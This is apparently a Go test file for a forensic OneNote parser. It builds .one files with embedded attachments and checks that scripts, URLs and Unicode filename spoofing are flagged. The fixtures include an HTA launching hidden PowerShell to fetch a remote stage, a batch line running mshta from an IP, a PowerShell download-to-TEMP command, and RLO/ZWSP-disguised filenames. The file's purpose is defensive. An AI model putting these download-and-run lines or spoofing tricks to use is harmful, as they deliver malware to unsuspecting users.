package onenote

import (
	"bytes"
	"crypto/sha256"
	"encoding/binary"
	"encoding/hex"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"unicode/utf16"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	if p.Name() != "onenote@1" {
		t.Fatalf("Name() = %q, want onenote@1", p.Name())
	}
	if p.ArtifactType() != model.ArtifactOneNoteDocument {
		t.Fatalf("ArtifactType() = %q, want %q", p.ArtifactType(), model.ArtifactOneNoteDocument)
	}

	if !p.Detect("Users/alice/Downloads/Notes.one") {
		t.Error("Detect(.one) = false, want true")
	}
	if !p.Detect("Users/alice/Documents/Open Notebook.onetoc2") {
		t.Error("Detect(.onetoc2) = false, want true")
	}
	for _, bad := range []string{"", "dir/", "._notes.one", "notes.docx", "notes.txt"} {
		if p.Detect(bad) {
			t.Errorf("Detect(%q) = true, want false", bad)
		}
	}

	if !p.ConfirmContent(oneNoteHeaderGUID) {
		t.Error("ConfirmContent(MS-ONESTORE GUID) = false, want true")
	}
	if !p.ConfirmContent(oneNoteTOCGUID) {
		t.Error("ConfirmContent(TOC GUID) = false, want true")
	}
	if !p.ConfirmContent(append([]byte("prefix"), fdsHeaderGUID...)) {
		t.Error("ConfirmContent(FDS GUID) = false, want true")
	}
	if p.ConfirmContent([]byte("plain text not onenote")) {
		t.Error("ConfirmContent(plain text) = true, want false")
	}
	if p.ConfirmContent([]byte{0x01, 0x02}) {
		t.Error("ConfirmContent(short) = true, want false")
	}
}

func TestCarveHTAAndBatchWithRLOFilenameSpoofing(t *testing.T) {
	pngData := append([]byte{0x89, 'P', 'N', 'G', '\r', '\n', 0x1A, '\n'}, bytes.Repeat([]byte{0x42}, 32)...)
	htaData := []byte(`<html><head><HTA:APPLICATION ID="app"/></head><script>var sh = new ActiveXObject("WScript.Shell"); sh.Run("powershell.exe -nop -w hidden -c iwr https://cdn.example.test/stage.ps1");</script></html>`)
	batData := []byte("@echo off\r\ncmd.exe /c mshta.exe http://198.51.100.88/run.hta\r\n")

	var buf bytes.Buffer
	buf.Write(oneNoteHeaderGUID)
	buf.Write(make([]byte, 32))

	// Embed UTF-16LE filenames including RLO (U+202E) and ZWSP (U+200B).
	buf.Write(encodeUTF16LE("button.png\x00"))
	buf.Write(make([]byte, 16))
	buf.Write(buildFDSObject(pngData, true, true))

	buf.Write(encodeUTF16LE("Invoice\u202Efdp.hta\x00"))
	buf.Write(make([]byte, 16))
	buf.Write(buildFDSObject(htaData, true, true))

	buf.Write(encodeUTF16LE("Notes\u200B.bat\x00"))
	buf.Write(make([]byte, 16))
	buf.Write(buildFDSObject(batData, true, false))

	p := writeTempFile(t, "delivery.one", buf.Bytes())
	res, err := New().ParseWithContext(p, parsers.ParseContext{
		EvidencePath: "Users/alice/Downloads/delivery.one",
	})
	if err != nil {
		t.Fatalf("ParseWithContext failed: %v", err)
	}
	if len(res.Events) != 3 {
		t.Fatalf("got %d events, want 3", len(res.Events))
	}

	// Object 0: benign PNG lure.
	ev0 := res.Events[0]
	if ev0.EventType != model.EventOneNoteAttachment {
		t.Errorf("ev0.EventType = %q, want %q", ev0.EventType, model.EventOneNoteAttachment)
	}
	if ev0.User != "alice" {
		t.Errorf("ev0.User = %q, want alice", ev0.User)
	}
	assertExtraEq(t, ev0.Extra, "magic", "PNG/JPEG")
	assertExtraEq(t, ev0.Extra, "byte_size", strconv.Itoa(len(pngData)))
	assertExtraEq(t, ev0.Extra, "sha256", sha256Hex(pngData))
	assertExtraEq(t, ev0.Extra, "is_executable_or_script", "false")
	assertExtraEq(t, ev0.Extra, "unicode_spoofing", "false")
	assertExtraEq(t, ev0.Extra, "footer_verified", "true")
	assertExtraEq(t, ev0.Extra, "attachment_filename", "button.png")

	// Object 1: malicious HTA with RLO filename.
	ev1 := res.Events[1]
	assertExtraEq(t, ev1.Extra, "magic", "HTA/HTML")
	assertExtraEq(t, ev1.Extra, "byte_size", strconv.Itoa(len(htaData)))
	assertExtraEq(t, ev1.Extra, "sha256", sha256Hex(htaData))
	assertExtraEq(t, ev1.Extra, "is_executable_or_script", "true")
	assertExtraEq(t, ev1.Extra, "unicode_spoofing", "true")
	assertExtraEq(t, ev1.Extra, "footer_verified", "true")
	assertExtraContains(t, ev1.Extra, "attachment_filename", "<U+202E>")
	assertExtraContains(t, ev1.Extra, "script_indicators", "ActiveXObject")
	assertExtraContains(t, ev1.Extra, "script_indicators", "WScript.Shell")
	assertExtraContains(t, ev1.Extra, "script_indicators", "powershell")
	assertExtraContains(t, ev1.Extra, "script_indicators", "https://")
	assertExtraContains(t, ev1.Extra, "urls", "https://cdn.example.test/stage.ps1")
	assertExtraContains(t, ev1.Extra, "preview", "WScript.Shell")

	// Object 2: malicious Batch with ZWSP filename.
	ev2 := res.Events[2]
	assertExtraEq(t, ev2.Extra, "magic", "Batch")
	assertExtraEq(t, ev2.Extra, "byte_size", strconv.Itoa(len(batData)))
	assertExtraEq(t, ev2.Extra, "sha256", sha256Hex(batData))
	assertExtraEq(t, ev2.Extra, "is_executable_or_script", "true")
	assertExtraEq(t, ev2.Extra, "unicode_spoofing", "true")
	assertExtraEq(t, ev2.Extra, "footer_verified", "true")
	assertExtraContains(t, ev2.Extra, "attachment_filename", "<U+200B>")
	assertExtraContains(t, ev2.Extra, "script_indicators", "cmd.exe")
	assertExtraContains(t, ev2.Extra, "script_indicators", "mshta")
	assertExtraContains(t, ev2.Extra, "script_indicators", "http://")
	assertExtraContains(t, ev2.Extra, "urls", "http://198.51.100.88/run.hta")
}

func TestCarveMagicTypesAndHostileBounds(t *testing.T) {
	// Minimal PE header.
	peData := make([]byte, 128)
	peData[0], peData[1] = 'M', 'Z'
	binary.LittleEndian.PutUint32(peData[60:64], 64)
	copy(peData[64:68], []byte{'P', 'E', 0x00, 0x00})

	zipData := append([]byte{'P', 'K', 0x03, 0x04}, make([]byte, 24)...)
	pdfData := []byte("%PDF-1.7\n1 0 obj\n<< /Type /Catalog >>\nendobj\n")
	psData := []byte("Invoke-WebRequest -Uri https://files.example.test/a.exe -OutFile $env:TEMP\\a.exe")
	vbsData := []byte(`Set o = CreateObject("WScript.Shell"): o.Run "wscript.exe test.vbs"`)

	var buf bytes.Buffer
	buf.Write(oneNoteHeaderGUID)

	// Hostile object with out-of-bounds cbLength must be skipped cleanly.
	buf.Write(fdsHeaderGUID)
	var huge [8]byte
	binary.LittleEndian.PutUint64(huge[:], 999_999_999)
	buf.Write(huge[:])
	buf.Write(make([]byte, 12))

	buf.Write(buildFDSObject(peData, true, true))
	buf.Write(buildFDSObject(zipData, true, true))
	buf.Write(buildFDSObject(pdfData, false, false)) // without footer
	buf.Write(buildFDSObject(psData, true, true))
	buf.Write(buildFDSObject(vbsData, true, true))

	p := writeTempFile(t, "multi.one", buf.Bytes())
	res, err := New().Parse(p)
	if err != nil {
		t.Fatalf("Parse failed: %v", err)
	}
	if len(res.Events) != 5 {
		t.Fatalf("got %d events, want 5", len(res.Events))
	}

	wantMagics := []string{"PE/MZ", "ZIP", "PDF", "PowerShell", "VBS/JS"}
	wantExec := []string{"true", "false", "false", "true", "true"}
	for i := range wantMagics {
		assertExtraEq(t, res.Events[i].Extra, "magic", wantMagics[i])
		assertExtraEq(t, res.Events[i].Extra, "is_executable_or_script", wantExec[i])
	}
	assertExtraEq(t, res.Events[2].Extra, "footer_verified", "false")
}

func TestCarveLimitAndEmptyOneNote(t *testing.T) {
	// Clean .one with no embedded attachments -> 0 events, no error.
	var empty bytes.Buffer
	empty.Write(oneNoteHeaderGUID)
	empty.Write(make([]byte, 64))
	pEmpty := writeTempFile(t, "empty.one", empty.Bytes())
	resEmpty, err := New().Parse(pEmpty)
	if err != nil {
		t.Fatalf("Parse(empty.one) error: %v", err)
	}
	if len(resEmpty.Events) != 0 {
		t.Fatalf("empty.one emitted %d events, want 0", len(resEmpty.Events))
	}

	// Container with 70 embedded objects -> capped at 64 with LimitReached=true.
	var many bytes.Buffer
	many.Write(oneNoteHeaderGUID)
	for i := 0; i < 70; i++ {
		many.Write(buildFDSObject([]byte("plain note text "+strconv.Itoa(i)), true, true))
	}
	pMany := writeTempFile(t, "many.one", many.Bytes())
	resMany, err := New().Parse(pMany)
	if err != nil {
		t.Fatalf("Parse(many.one) error: %v", err)
	}
	if len(resMany.Events) != maxCarvedObjects {
		t.Fatalf("got %d events, want cap %d", len(resMany.Events), maxCarvedObjects)
	}
	if resMany.Coverage == nil || !resMany.Coverage.LimitReached {
		t.Error("expected Coverage.LimitReached = true")
	}
}

// ---------------- Test Helpers ----------------

func writeTempFile(t *testing.T, name string, data []byte) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, data, 0o600); err != nil {
		t.Fatalf("write %s: %v", name, err)
	}
	return p
}

func buildFDSObject(payload []byte, withFooter bool, padTo8 bool) []byte {
	var buf bytes.Buffer
	buf.Write(fdsHeaderGUID)
	var lenBuf [8]byte
	binary.LittleEndian.PutUint64(lenBuf[:], uint64(len(payload)))
	buf.Write(lenBuf[:])
	buf.Write(make([]byte, 12)) // unused (4) + reserved (8)
	buf.Write(payload)
	if padTo8 {
		if pad := (8 - (len(payload) % 8)) % 8; pad > 0 {
			buf.Write(make([]byte, pad))
		}
	}
	if withFooter {
		buf.Write(fdsFooterGUID)
	}
	return buf.Bytes()
}

func encodeUTF16LE(s string) []byte {
	u := utf16.Encode([]rune(s))
	out := make([]byte, len(u)*2)
	for i, c := range u {
		binary.LittleEndian.PutUint16(out[i*2:], c)
	}
	return out
}

func sha256Hex(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func assertExtraEq(t *testing.T, extra map[string]string, key, want string) {
	t.Helper()
	if got := extra[key]; got != want {
		t.Errorf("Extra[%q] = %q, want %q", key, got, want)
	}
}

func assertExtraContains(t *testing.T, extra map[string]string, key, substr string) {
	t.Helper()
	if got := extra[key]; !strings.Contains(got, substr) {
		t.Errorf("Extra[%q] = %q, want substring %q", key, got, substr)
	}
}
